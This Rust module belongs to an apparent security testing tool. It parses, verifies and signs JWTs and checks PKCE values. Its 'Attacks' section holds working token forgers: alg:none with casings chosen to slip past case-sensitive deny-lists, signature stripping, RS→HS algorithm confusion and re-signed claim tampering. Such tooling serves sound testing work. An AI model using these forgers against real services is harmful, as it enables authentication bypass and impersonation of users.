//! JWT (JWS) tooling, PKCE maths and the token attacks.
//!
//! A JWT here is a three-part JWS. JWE (five parts) is recognised and
//! refused — we do not decrypt. Parsing is lenient about base64 padding
//! and alphabet; everything else is exact so a re-signed token is
//! byte-reproducible.
//!
//! Signatures: HMAC (HS256/384/512) built on `sha2`, and RSA
//! (RS256/384/512 PKCS#1 v1.5, PS256/384/512 PSS verify) through the `rsa`
//! crate. ECDSA (ES*) and EdDSA are recognised for display but not yet
//! verified or signed here. PKCE is plain and S256 per RFC 7636.

use base64::Engine as _;
use base64::engine::general_purpose::{STANDARD_NO_PAD, URL_SAFE_NO_PAD as B64};
use rsa::pkcs1::{DecodeRsaPrivateKey, DecodeRsaPublicKey};
use rsa::pkcs8::{DecodePrivateKey, DecodePublicKey};
use rsa::sha2::{
    Digest as RsaDigest, Sha256 as RsaSha256, Sha384 as RsaSha384, Sha512 as RsaSha512,
};
use rsa::{Pkcs1v15Sign, PrivateKey, Pss, PublicKey};
use serde_json::Value;
use sha2::{Digest, Sha256, Sha384, Sha512};

use crate::AuthError;

// ---------------------------------------------------------------------------
// Algorithms
// ---------------------------------------------------------------------------

/// A JWS `alg`. ES* and EdDSA are carried for display; verifying and
/// signing them is not implemented in this module yet.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Alg {
    Hs256,
    Hs384,
    Hs512,
    Rs256,
    Rs384,
    Rs512,
    Ps256,
    Ps384,
    Ps512,
    Es256,
    Es384,
    Es512,
    EdDsa,
    None,
}

impl Alg {
    /// Parse a header `alg`. `none` matches case-insensitively, as the
    /// `alg:none` attack relies on `None`, `NONE`, `nOnE` and so on.
    pub fn parse(s: &str) -> Option<Alg> {
        if s.eq_ignore_ascii_case("none") {
            return Some(Alg::None);
        }
        Some(match s {
            "HS256" => Alg::Hs256,
            "HS384" => Alg::Hs384,
            "HS512" => Alg::Hs512,
            "RS256" => Alg::Rs256,
            "RS384" => Alg::Rs384,
            "RS512" => Alg::Rs512,
            "PS256" => Alg::Ps256,
            "PS384" => Alg::Ps384,
            "PS512" => Alg::Ps512,
            "ES256" => Alg::Es256,
            "ES384" => Alg::Es384,
            "ES512" => Alg::Es512,
            "EdDSA" => Alg::EdDsa,
            _ => return None,
        })
    }

    /// The canonical JWS name, as it must appear in the header.
    pub fn name(&self) -> &'static str {
        match self {
            Alg::Hs256 => "HS256",
            Alg::Hs384 => "HS384",
            Alg::Hs512 => "HS512",
            Alg::Rs256 => "RS256",
            Alg::Rs384 => "RS384",
            Alg::Rs512 => "RS512",
            Alg::Ps256 => "PS256",
            Alg::Ps384 => "PS384",
            Alg::Ps512 => "PS512",
            Alg::Es256 => "ES256",
            Alg::Es384 => "ES384",
            Alg::Es512 => "ES512",
            Alg::EdDsa => "EdDSA",
            Alg::None => "none",
        }
    }

    /// Whether this module can verify and sign tokens with this algorithm.
    pub fn supported(&self) -> bool {
        matches!(
            self,
            Alg::Hs256
                | Alg::Hs384
                | Alg::Hs512
                | Alg::Rs256
                | Alg::Rs384
                | Alg::Rs512
                | Alg::Ps256
                | Alg::Ps384
                | Alg::Ps512
                | Alg::None
        )
    }
}

// ---------------------------------------------------------------------------
// Parsing
// ---------------------------------------------------------------------------

/// A parsed JWS: the three base64url segments as received, plus the decoded
/// header, claims and signature bytes.
#[derive(Clone, Debug, serde::Serialize)]
pub struct Jwt {
    /// The token text as parsed (after any `Bearer ` prefix is stripped).
    pub raw: String,
    pub header_b64: String,
    pub payload_b64: String,
    pub signature_b64: String,
    /// The decoded header, always JSON.
    pub header: Value,
    /// The decoded payload. Usually a JSON object; [`Value::Null`] when the
    /// payload is not JSON (e.g. a nested token).
    pub claims: Value,
    /// The raw signature bytes (not serialized; see `signature_b64`).
    #[serde(skip)]
    pub signature: Vec<u8>,
}

/// Strip a `Bearer ` / `bearer ` prefix and surrounding space.
pub fn strip_bearer(s: &str) -> &str {
    let t = s.trim();
    t.strip_prefix("Bearer ")
        .or_else(|| t.strip_prefix("bearer "))
        .unwrap_or(t)
        .trim()
}

fn b64_lenient(s: &str) -> Result<Vec<u8>, AuthError> {
    let s = s.trim_end_matches('=');
    B64.decode(s)
        .or_else(|_| STANDARD_NO_PAD.decode(s))
        .map_err(Into::into)
}

impl Jwt {
    /// Parse a compact JWS. Refuses a JWE (five parts) and anything that is
    /// not three dot-separated segments.
    pub fn parse(token: &str) -> Result<Jwt, AuthError> {
        let t = strip_bearer(token);
        let segs: Vec<&str> = t.split('.').collect();
        if segs.len() == 5 {
            return Err(AuthError::NotAToken(
                "looks like a JWE (5 parts); only JWS is supported".into(),
            ));
        }
        if segs.len() != 3 {
            return Err(AuthError::NotAToken(format!(
                "expected 3 dot-separated parts, got {}",
                segs.len()
            )));
        }
        let header_raw = b64_lenient(segs[0])?;
        let payload_raw = b64_lenient(segs[1])?;
        let signature = b64_lenient(segs[2])?;
        let header: Value = serde_json::from_slice(&header_raw)?;
        let claims: Value = serde_json::from_slice(&payload_raw).unwrap_or(Value::Null);
        Ok(Jwt {
            raw: t.to_string(),
            header_b64: segs[0].to_string(),
            payload_b64: segs[1].to_string(),
            signature_b64: segs[2].to_string(),
            header,
            claims,
            signature,
        })
    }

    /// The `alg` from the header, if it is one we recognise.
    pub fn alg(&self) -> Option<Alg> {
        self.header
            .get("alg")
            .and_then(|v| v.as_str())
            .and_then(Alg::parse)
    }

    pub fn kid(&self) -> Option<&str> {
        self.header.get("kid").and_then(|v| v.as_str())
    }

    pub fn typ(&self) -> Option<&str> {
        self.header.get("typ").and_then(|v| v.as_str())
    }

    /// The bytes a signature covers: `header_b64 . payload_b64`.
    pub fn signing_input(&self) -> String {
        format!("{}.{}", self.header_b64, self.payload_b64)
    }
}

// ---------------------------------------------------------------------------
// Claim review
// ---------------------------------------------------------------------------

/// A read of the standard claims, with validity judged against a `now`
/// (Unix seconds).
#[derive(Clone, Debug, Default, PartialEq, serde::Serialize)]
pub struct ClaimsReview {
    pub exp: Option<i64>,
    pub nbf: Option<i64>,
    pub iat: Option<i64>,
    pub iss: Option<String>,
    pub aud: Vec<String>,
    pub sub: Option<String>,
    pub jti: Option<String>,
    pub nonce: Option<String>,
    pub expired: Option<bool>,
    pub not_yet_valid: Option<bool>,
    pub notes: Vec<String>,
}

/// Summarise the standard claims. `now` is Unix seconds.
pub fn review_claims(claims: &Value, now: i64) -> ClaimsReview {
    let num = |k: &str| {
        claims
            .get(k)
            .and_then(|v| v.as_i64().or_else(|| v.as_f64().map(|f| f as i64)))
    };
    let txt = |k: &str| {
        claims
            .get(k)
            .and_then(|v| v.as_str())
            .map(|s| s.to_string())
    };
    let aud = match claims.get("aud") {
        Some(Value::String(a)) => vec![a.clone()],
        Some(Value::Array(a)) => a
            .iter()
            .filter_map(|v| v.as_str().map(|s| s.to_string()))
            .collect(),
        _ => Vec::new(),
    };

    let exp = num("exp");
    let nbf = num("nbf");
    let expired = exp.map(|e| now >= e);
    let not_yet_valid = nbf.map(|n| now < n);

    let mut notes = Vec::new();
    if expired == Some(true) {
        notes.push("expired: exp is in the past".to_string());
    }
    if not_yet_valid == Some(true) {
        notes.push("not yet valid: nbf is in the future".to_string());
    }
    if exp.is_none() {
        notes.push("no exp claim: the token does not expire".to_string());
    }

    ClaimsReview {
        exp,
        nbf,
        iat: num("iat"),
        iss: txt("iss"),
        aud,
        sub: txt("sub"),
        jti: txt("jti"),
        nonce: txt("nonce"),
        expired,
        not_yet_valid,
        notes,
    }
}

// ---------------------------------------------------------------------------
// Keys
// ---------------------------------------------------------------------------

/// A key for verifying a signature.
#[derive(Clone)]
pub enum VerifyKey {
    /// The shared secret for HS*.
    Hmac(Vec<u8>),
    /// An RSA public key for RS*/PS*.
    Rsa(Box<PublicKey>),
}

/// A key for signing.
#[derive(Clone)]
pub enum SignKey {
    Hmac(Vec<u8>),
    Rsa(Box<PrivateKey>),
}

/// Read an RSA public key from PEM (SPKI `PUBLIC KEY` or PKCS#1
/// `RSA PUBLIC KEY`).
pub fn rsa_public_from_pem(pem: &str) -> Result<PublicKey, AuthError> {
    PublicKey::from_public_key_pem(pem)
        .map_err(|e| AuthError::Key(e.to_string()))
        .or_else(|_| PublicKey::from_pkcs1_pem(pem).map_err(|e| AuthError::Key(e.to_string())))
}

/// Read an RSA private key from PEM (PKCS#8 `PRIVATE KEY` or PKCS#1
/// `RSA PRIVATE KEY`).
pub fn rsa_private_from_pem(pem: &str) -> Result<PrivateKey, AuthError> {
    PrivateKey::from_pkcs8_pem(pem)
        .map_err(|e| AuthError::Key(e.to_string()))
        .or_else(|_| PrivateKey::from_pkcs1_pem(pem).map_err(|e| AuthError::Key(e.to_string())))
}

// ---------------------------------------------------------------------------
// HMAC and constant-time compare
// ---------------------------------------------------------------------------

fn hmac<D: Digest>(key: &[u8], msg: &[u8], block: usize) -> Vec<u8> {
    let mut k = if key.len() > block {
        D::digest(key).to_vec()
    } else {
        key.to_vec()
    };
    k.resize(block, 0);
    let ipad: Vec<u8> = k.iter().map(|b| b ^ 0x36).collect();
    let opad: Vec<u8> = k.iter().map(|b| b ^ 0x5c).collect();
    let mut inner = D::new();
    inner.update(&ipad);
    inner.update(msg);
    let ih = inner.finalize();
    let mut outer = D::new();
    outer.update(&opad);
    outer.update(&ih[..]);
    outer.finalize().to_vec()
}

fn hmac_for(alg: Alg, key: &[u8], msg: &[u8]) -> Option<Vec<u8>> {
    Some(match alg {
        Alg::Hs256 => hmac::<Sha256>(key, msg, 64),
        Alg::Hs384 => hmac::<Sha384>(key, msg, 128),
        Alg::Hs512 => hmac::<Sha512>(key, msg, 128),
        _ => return None,
    })
}

fn ct_eq(a: &[u8], b: &[u8]) -> bool {
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0u8;
    for (x, y) in a.iter().zip(b) {
        diff |= x ^ y;
    }
    diff == 0
}

// ---------------------------------------------------------------------------
// Verify
// ---------------------------------------------------------------------------

/// Verify a token's signature. `Ok(false)` means the signature did not
/// check out (including an `alg:none` token, which is never valid). An
/// algorithm/key mismatch, or an unsupported algorithm, is an error.
pub fn verify(jwt: &Jwt, key: &VerifyKey) -> Result<bool, AuthError> {
    let alg = jwt
        .alg()
        .ok_or_else(|| AuthError::Unsupported("header has no known alg".into()))?;
    let si = jwt.signing_input();
    match (alg, key) {
        (Alg::None, _) => Ok(false),
        (Alg::Hs256 | Alg::Hs384 | Alg::Hs512, VerifyKey::Hmac(secret)) => {
            let want = hmac_for(alg, secret, si.as_bytes()).expect("hmac alg");
            Ok(ct_eq(&want, &jwt.signature))
        }
        (Alg::Rs256, VerifyKey::Rsa(pk)) => Ok(pk
            .verify(
                Pkcs1v15Sign::new::<RsaSha256>(),
                &RsaSha256::digest(si.as_bytes()),
                &jwt.signature,
            )
            .is_ok()),
        (Alg::Rs384, VerifyKey::Rsa(pk)) => Ok(pk
            .verify(
                Pkcs1v15Sign::new::<RsaSha384>(),
                &RsaSha384::digest(si.as_bytes()),
                &jwt.signature,
            )
            .is_ok()),
        (Alg::Rs512, VerifyKey::Rsa(pk)) => Ok(pk
            .verify(
                Pkcs1v15Sign::new::<RsaSha512>(),
                &RsaSha512::digest(si.as_bytes()),
                &jwt.signature,
            )
            .is_ok()),
        (Alg::Ps256, VerifyKey::Rsa(pk)) => Ok(pk
            .verify(
                Pss::<RsaSha256>::new(),
                &RsaSha256::digest(si.as_bytes()),
                &jwt.signature,
            )
            .is_ok()),
        (Alg::Ps384, VerifyKey::Rsa(pk)) => Ok(pk
            .verify(
                Pss::<RsaSha384>::new(),
                &RsaSha384::digest(si.as_bytes()),
                &jwt.signature,
            )
            .is_ok()),
        (Alg::Ps512, VerifyKey::Rsa(pk)) => Ok(pk
            .verify(
                Pss::<RsaSha512>::new(),
                &RsaSha512::digest(si.as_bytes()),
                &jwt.signature,
            )
            .is_ok()),
        (Alg::Es256 | Alg::Es384 | Alg::Es512 | Alg::EdDsa, _) => Err(AuthError::Unsupported(
            format!("verifying {} is not implemented yet", alg.name()),
        )),
        (a, _) => Err(AuthError::Unsupported(format!(
            "{} needs a matching key type",
            a.name()
        ))),
    }
}

// ---------------------------------------------------------------------------
// Sign
// ---------------------------------------------------------------------------

/// Build and sign a compact JWS from a header and claims. `alg` is written
/// into the header; `typ` defaults to `JWT` if the header has none.
pub fn sign(header: &Value, claims: &Value, alg: Alg, key: &SignKey) -> Result<String, AuthError> {
    let mut h = if header.is_object() {
        header.clone()
    } else {
        Value::Object(serde_json::Map::new())
    };
    h["alg"] = Value::String(alg.name().to_string());
    if h.get("typ").is_none() {
        h["typ"] = Value::String("JWT".to_string());
    }

    let hb = B64.encode(serde_json::to_vec(&h)?);
    let pb = B64.encode(serde_json::to_vec(claims)?);
    let si = format!("{hb}.{pb}");

    let sig: Vec<u8> = match (alg, key) {
        (Alg::None, _) => Vec::new(),
        (Alg::Hs256 | Alg::Hs384 | Alg::Hs512, SignKey::Hmac(secret)) => {
            hmac_for(alg, secret, si.as_bytes()).expect("hmac alg")
        }
        (Alg::Rs256, SignKey::Rsa(sk)) => sk
            .sign(
                Pkcs1v15Sign::new::<RsaSha256>(),
                &RsaSha256::digest(si.as_bytes()),
            )
            .map_err(|e| AuthError::Crypto(e.to_string()))?,
        (Alg::Rs384, SignKey::Rsa(sk)) => sk
            .sign(
                Pkcs1v15Sign::new::<RsaSha384>(),
                &RsaSha384::digest(si.as_bytes()),
            )
            .map_err(|e| AuthError::Crypto(e.to_string()))?,
        (Alg::Rs512, SignKey::Rsa(sk)) => sk
            .sign(
                Pkcs1v15Sign::new::<RsaSha512>(),
                &RsaSha512::digest(si.as_bytes()),
            )
            .map_err(|e| AuthError::Crypto(e.to_string()))?,
        (Alg::Ps256 | Alg::Ps384 | Alg::Ps512, _) => {
            return Err(AuthError::Unsupported(
                "signing PS* (RSA-PSS) is not implemented yet; use RS* or verify only".into(),
            ));
        }
        (a, _) => {
            return Err(AuthError::Unsupported(format!(
                "signing {} is not implemented yet",
                a.name()
            )));
        }
    };

    Ok(format!("{si}.{}", B64.encode(sig)))
}

// ---------------------------------------------------------------------------
// Attacks
// ---------------------------------------------------------------------------

/// One entry in the attack catalogue the clients list.
#[derive(Clone, Copy, Debug, serde::Serialize)]
pub struct AttackInfo {
    pub id: &'static str,
    pub name: &'static str,
    pub description: &'static str,
    /// Whether the attack needs an extra input (e.g. the server's RSA
    /// public key for algorithm confusion, or a signing key to re-sign).
    pub needs_input: bool,
}

/// The token attacks this module can build.
pub fn attack_catalogue() -> &'static [AttackInfo] {
    &[
        AttackInfo {
            id: "alg-none",
            name: "alg:none",
            description: "Set the header alg to \"none\" and drop the signature. \
                          Succeeds against a verifier that honours the unsecured JWS.",
            needs_input: false,
        },
        AttackInfo {
            id: "strip-signature",
            name: "Signature stripping",
            description: "Keep the header and payload but send an empty signature. \
                          Succeeds against a verifier that never checks the signature.",
            needs_input: false,
        },
        AttackInfo {
            id: "algorithm-confusion",
            name: "RS→HS algorithm confusion",
            description: "Re-sign as HS256 using the server's RSA public key as the \
                          HMAC secret. Succeeds against a verifier that picks the \
                          algorithm from the token, not from its configured key.",
            needs_input: true,
        },
        AttackInfo {
            id: "tamper",
            name: "Claim tampering (re-sign)",
            description: "Change claims and re-sign with a key you supply. Demonstrates \
                          what a forged-but-validly-signed token would do.",
            needs_input: true,
        },
    ]
}

/// A forged token plus a one-line note on what it demonstrates.
#[derive(Clone, Debug)]
pub struct Forged {
    pub token: String,
    pub note: String,
}

/// How the `alg:none` header should be cased, to get past a case-sensitive
/// deny-list.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum NoneCase {
    Lower,
    Upper,
    Title,
    Mixed,
}

impl NoneCase {
    fn text(self) -> &'static str {
        match self {
            NoneCase::Lower => "none",
            NoneCase::Upper => "NONE",
            NoneCase::Title => "None",
            NoneCase::Mixed => "nOnE",
        }
    }
}

/// Build an `alg:none` token: the header's `alg` becomes `none` (in the
/// chosen casing) and the signature is empty. `claims`, when given,
/// replaces the payload.
pub fn forge_alg_none(
    jwt: &Jwt,
    claims: Option<&Value>,
    case: NoneCase,
) -> Result<Forged, AuthError> {
    let mut h = jwt.header.clone();
    if !h.is_object() {
        h = Value::Object(serde_json::Map::new());
    }
    h["alg"] = Value::String(case.text().to_string());
    let payload = claims.unwrap_or(&jwt.claims);
    let hb = B64.encode(serde_json::to_vec(&h)?);
    let pb = B64.encode(serde_json::to_vec(payload)?);
    Ok(Forged {
        token: format!("{hb}.{pb}."),
        note: format!("alg set to \"{}\", signature empty", case.text()),
    })
}

/// Keep the header and payload (signing them unchanged is optional) but
/// empty the signature segment.
pub fn forge_strip_signature(jwt: &Jwt) -> Forged {
    Forged {
        token: format!("{}.{}.", jwt.header_b64, jwt.payload_b64),
        note: "signature segment emptied; header and payload unchanged".to_string(),
    }
}

/// RS→HS algorithm confusion: re-sign the (optionally edited) claims as
/// HS256, using the bytes of the server's RSA public-key PEM as the HMAC
/// secret.
pub fn forge_algorithm_confusion(
    jwt: &Jwt,
    rsa_public_pem: &str,
    claims: Option<&Value>,
) -> Result<Forged, AuthError> {
    // Confirm the PEM is a real RSA public key, so the attack input is
    // what the operator thinks it is.
    rsa_public_from_pem(rsa_public_pem)?;
    let payload = claims.unwrap_or(&jwt.claims);
    let token = sign(
        &jwt.header,
        payload,
        Alg::Hs256,
        &SignKey::Hmac(rsa_public_pem.as_bytes().to_vec()),
    )?;
    Ok(Forged {
        token,
        note: "HS256, signed with the RSA public-key PEM as the HMAC secret".to_string(),
    })
}

/// Merge `overrides` (an object) into `base` (an object), returning a new
/// value. Used to tamper with specific claims while keeping the rest.
pub fn merge_claims(base: &Value, overrides: &Value) -> Value {
    let mut out = base.clone();
    if let (Some(o), Some(ov)) = (out.as_object_mut(), overrides.as_object()) {
        for (k, v) in ov {
            o.insert(k.clone(), v.clone());
        }
    }
    out
}

// ---------------------------------------------------------------------------
// PKCE (RFC 7636)
// ---------------------------------------------------------------------------

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum PkceMethod {
    Plain,
    S256,
}

impl PkceMethod {
    pub fn parse(s: &str) -> Option<PkceMethod> {
        match s {
            "plain" => Some(PkceMethod::Plain),
            "S256" => Some(PkceMethod::S256),
            _ => None,
        }
    }

    pub fn name(&self) -> &'static str {
        match self {
            PkceMethod::Plain => "plain",
            PkceMethod::S256 => "S256",
        }
    }
}

/// Compute the PKCE `code_challenge` for a `code_verifier`.
pub fn pkce_challenge(verifier: &str, method: PkceMethod) -> String {
    match method {
        PkceMethod::Plain => verifier.to_string(),
        PkceMethod::S256 => B64.encode(Sha256::digest(verifier.as_bytes())),
    }
}

/// The result of checking a (verifier, challenge, method) triple.
#[derive(Clone, Debug, PartialEq)]
pub struct PkceCheck {
    pub method: PkceMethod,
    pub expected: String,
    pub given: String,
    pub matches: bool,
    pub notes: Vec<String>,
}

/// Check that a `code_challenge` matches a `code_verifier` under `method`,
/// and flag weaknesses (plain method, out-of-range verifier length).
pub fn pkce_check(verifier: &str, challenge: &str, method: PkceMethod) -> PkceCheck {
    let expected = pkce_challenge(verifier, method);
    let mut notes = Vec::new();
    let len = verifier.chars().count();
    if !(43..=128).contains(&len) {
        notes.push(format!(
            "verifier length {len} is outside RFC 7636's 43–128 characters"
        ));
    }
    if method == PkceMethod::Plain {
        notes.push(
            "plain method: the challenge equals the verifier, so anyone who sees the \
             authorization request can replay it — prefer S256"
                .to_string(),
        );
    }
    PkceCheck {
        method,
        matches: ct_eq(expected.as_bytes(), challenge.as_bytes()),
        expected,
        given: challenge.to_string(),
        notes,
    }
}

#[cfg(test)]
mod tests;
